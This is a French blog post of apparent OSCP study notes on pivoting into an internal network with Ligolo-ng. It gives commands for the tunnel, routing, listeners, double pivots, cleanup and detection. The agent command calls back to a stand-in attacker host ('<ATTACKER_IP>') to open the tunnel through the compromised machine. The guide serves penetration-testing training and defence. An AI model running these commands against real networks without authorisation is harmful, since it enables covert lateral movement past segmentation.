---
lang: fr
title: "Pivoter avec Ligolo-ng, étape par étape"
permalink: /posts/pivoting-with-ligolo-ng/
date: 2026-12-27 09:00:00 +0100
categories: [OSCP Notes, Pivoting]
tags: [oscp, pivoting, ligolo-ng, networking]
description: "Atteindre un réseau interne à travers une machine compromise : le tunnel, les routes, le chemin de retour et les pièges habituels."
---

## Quand l'utiliser

Vous pouvez lancer un programme sur une machine qui a accès à un réseau que vous n'atteignez pas. Ligolo-ng donne à votre machine une interface réseau vers lui, donc vos outils fonctionnent sans `proxychains`.

Deux rôles à ne pas mélanger : le **proxy** tourne chez vous et porte la console ; l'**agent** tourne sur le pivot, n'a pas besoin de droits administrateur, et se connecte vers vous.

## Commandes rapides

**1. Sur votre machine**, créer l'interface et lancer le proxy :

```bash
sudo ip tuntap add user $(whoami) mode tun ligolo
sudo ip link set ligolo up
sudo ligolo-proxy -selfcert -laddr 0.0.0.0:11601
```

**2. Sur le pivot**, lancer l'agent :

```bash
./agent -connect <ATTACKER_IP>:11601 -ignore-cert
```

**3. Dans la console du proxy**, choisir la session, lire les réseaux du pivot et démarrer le tunnel :

```text
session
ifconfig
start
```

**4. Dans un terminal normal sur votre machine**, ajouter la route vers le réseau situé *derrière* le pivot :

```bash
ip route get <PIVOT_IP>
sudo ip route add 10.1.2.0/24 dev ligolo
ip route show dev ligolo
nmap -sT -Pn 10.1.2.15
```

## Comment ça marche

L'interface reçoit des paquets IP de votre machine. Le proxy les envoie dans la connexion TLS, et l'agent ouvre des connexions ordinaires sur le réseau interne. Comme c'est l'agent qui se connecte vers vous, le filtrage entrant du pivot ne gêne pas.

Puisque l'agent ouvre de vraies connexions, un scan SYN n'apporte rien ici : utilisez `-sT`, et `-Pn` pour éviter des résultats de ping trompeurs.

### Atteindre le localhost du pivot

Un service qui écoute sur `127.0.0.1` du pivot n'a pas d'adresse dans le réseau interne. Ligolo-ng réserve `240.0.0.1` pour cela :

```bash
sudo ip route add 240.0.0.1/32 dev ligolo
curl http://240.0.0.1:8080
```

### Permettre à une machine interne de vous joindre

Une machine interne ne peut souvent pas se connecter à la vôtre, seulement au pivot. Un listener ouvre un port **sur le pivot** et le redirige vers votre machine :

```text
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
listener_list
```

La machine interne se connecte alors à l'adresse du pivot sur le port 30000, et vous recevez la connexion sur le port 10000. Le même listener peut servir un fichier en HTTP.

### Un second pivot

Depuis la session du pivot A, rediriger le port du proxy, puis connecter l'agent de la machine B vers A :

```text
listener_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp
```

```bash
./agent -connect <PIVOT_A_IP>:11601 -ignore-cert
sudo ip tuntap add user $(whoami) mode tun ligolo2
sudo ip link set ligolo2 up
sudo ip route add 10.1.3.0/24 dev ligolo2
```

Dans la console, choisir la session de B et la démarrer sur la seconde interface avec `start --tun ligolo2`.

## Erreurs fréquentes

- **Router le réseau que vous utilisez déjà pour joindre le pivot.** La connexion se coupe elle-même. Vérifiez d'abord avec `ip route get` ; pour réparer, supprimez la route.
- **Ajouter la route et oublier `start`.**
- **Envoyer vers votre propre adresse la connexion d'une machine interne.** Elle doit viser le pivot et le port du listener.
- **Un service web qui répond 400 ou 403.** Il vérifie peut-être l'en-tête `Host` : envoyez `Host: localhost`, ou utilisez une redirection locale SSH.

## Nettoyer

```bash
sudo ip route del 10.1.2.0/24 dev ligolo
sudo ip link delete ligolo
```

Supprimez aussi l'agent du pivot, et notez son emplacement et l'heure dans le rapport.

## Détection et atténuation

- `-ignore-cert` accepte n'importe quel certificat. En mission, utilisez `-accept-fingerprint` pour que l'agent ne parle qu'à votre proxy.
- Filtrer le trafic sortant : un serveur a rarement besoin d'ouvrir des connexions vers des adresses inconnues, même sur le port 443.
- Chercher les sessions TLS longues avec un certificat auto-signé, et un serveur qui se connecte soudain à de nombreuses machines internes.
- Segmenter : une machine à deux cartes réseau est un pont entre deux zones, et doit être traitée comme telle.

## Références

- [Ligolo-ng](https://github.com/nicocha30/ligolo-ng) et sa [documentation](https://docs.ligolo.ng/)
- [MITRE ATT&CK T1572 : Protocol Tunneling](https://attack.mitre.org/techniques/T1572/)
